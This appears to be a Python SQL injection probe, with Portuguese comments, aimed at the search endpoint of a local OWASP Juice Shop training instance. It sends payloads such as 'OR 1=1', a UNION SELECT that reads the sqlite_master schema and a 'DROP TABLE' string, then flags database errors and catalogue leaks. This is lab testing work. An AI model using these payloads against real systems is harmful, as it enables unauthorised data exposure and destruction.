#!/usr/bin/env python3
"""
Verificação Defensiva de Controle de Segurança — PTES (SQL Injection Testing / Technical Guidelines)
Alvo: OWASP Juice Shop (http://localhost:3000/rest/products/search?q=)
Objetivo: Sondagem ampla em fluxo único com termos de busca contendo caracteres especiais e
estruturas incomuns, sem classificar por técnica, reportando comportamentos anômalos
(erro 500, mensagem de erro de banco/esquema exposto) versus comportamento esperado.
"""

import urllib.parse
import requests

BASE_URL = "http://localhost:3000"
SEARCH_ENDPOINT = f"{BASE_URL}/rest/products/search"
TIMEOUT = 10

SEARCH_PROBES = [
    "apple",
    "'",
    "\"",
    "'))",
    "';--",
    "apple'--",
    "apple')) OR 1=1--",
    "')) UNION SELECT 1,2--",
    "')) UNION SELECT id,tbl_name,sql,4,5,6,7,8,9 FROM sqlite_master--",
    "%00'",
    "\\'; DROP TABLE--",
    "12345')) AND (SELECT 1 FROM sqlite_master)--",
]

ERROR_MARKERS = [
    "sqlite_error",
    "sequelizedatabaseerror",
    "syntax error",
    "select * from products",
    "create table",
    "near \"",
]


def check_markers(text: str) -> list[str]:
    lower = text.lower()
    return [m for m in ERROR_MARKERS if m in lower]


def run_ptes_search_probe():
    print("=" * 78)
    print("SONDAGEM DE VALIDAÇÃO DE ENTRADA — PTES (/rest/products/search?q=)")
    print("=" * 78)

    expected_list = []
    anomalous_list = []

    for idx, term in enumerate(SEARCH_PROBES, start=1):
        encoded = urllib.parse.quote(term, safe="")
        url = f"{SEARCH_ENDPOINT}?q={encoded}"
        try:
            resp = requests.get(url, timeout=TIMEOUT)
            status = resp.status_code
            body = resp.text
        except requests.RequestException as exc:
            anomalous_list.append((term, "ERR", f"Exceção HTTP: {exc}"))
            print(f"[{idx:02d}] q={term!r} -> ANÔMALO (Exceção: {exc})")
            continue

        markers = check_markers(body)
        item_count = 0
        if status == 200:
            try:
                item_count = len(resp.json().get("data", []))
            except Exception:
                pass

        if status >= 500 or markers:
            reason = f"HTTP {status} com vazamento de estrutura/erro de banco: {markers}"
            anomalous_list.append((term, status, reason))
            print(f"[{idx:02d}] q={term!r} | HTTP {status} | Itens: {item_count} -> ANÔMALO ({reason})")
        elif status == 200 and item_count > 10 and "or 1=1" in term.lower():
            reason = f"HTTP 200 retornou catálogo completo ({item_count} itens) por condição injetada"
            anomalous_list.append((term, status, reason))
            print(f"[{idx:02d}] q={term!r} | HTTP {status} | Itens: {item_count} -> ANÔMALO ({reason})")
        else:
            expected_list.append((term, status, f"HTTP {status} controlado ({item_count} itens)"))
            print(f"[{idx:02d}] q={term!r} | HTTP {status} | Itens: {item_count} -> ESPERADO")

    print("\n" + "=" * 78)
    print("RESUMO DA SONDAGEM PTES (/rest/products/search)")
    print("=" * 78)
    print(f"Total de termos testados    : {len(SEARCH_PROBES)}")
    print(f"Comportamento esperado (OK) : {len(expected_list)}")
    print(f"Comportamento anômalo       : {len(anomalous_list)}")

    if anomalous_list:
        print("\nTermos que causaram comportamento anômalo:")
        for term, status, reason in anomalous_list:
            print(f"  - q={term!r} (HTTP {status}): {reason}")
    print("=" * 78)


if __name__ == "__main__":
    run_ptes_search_probe()
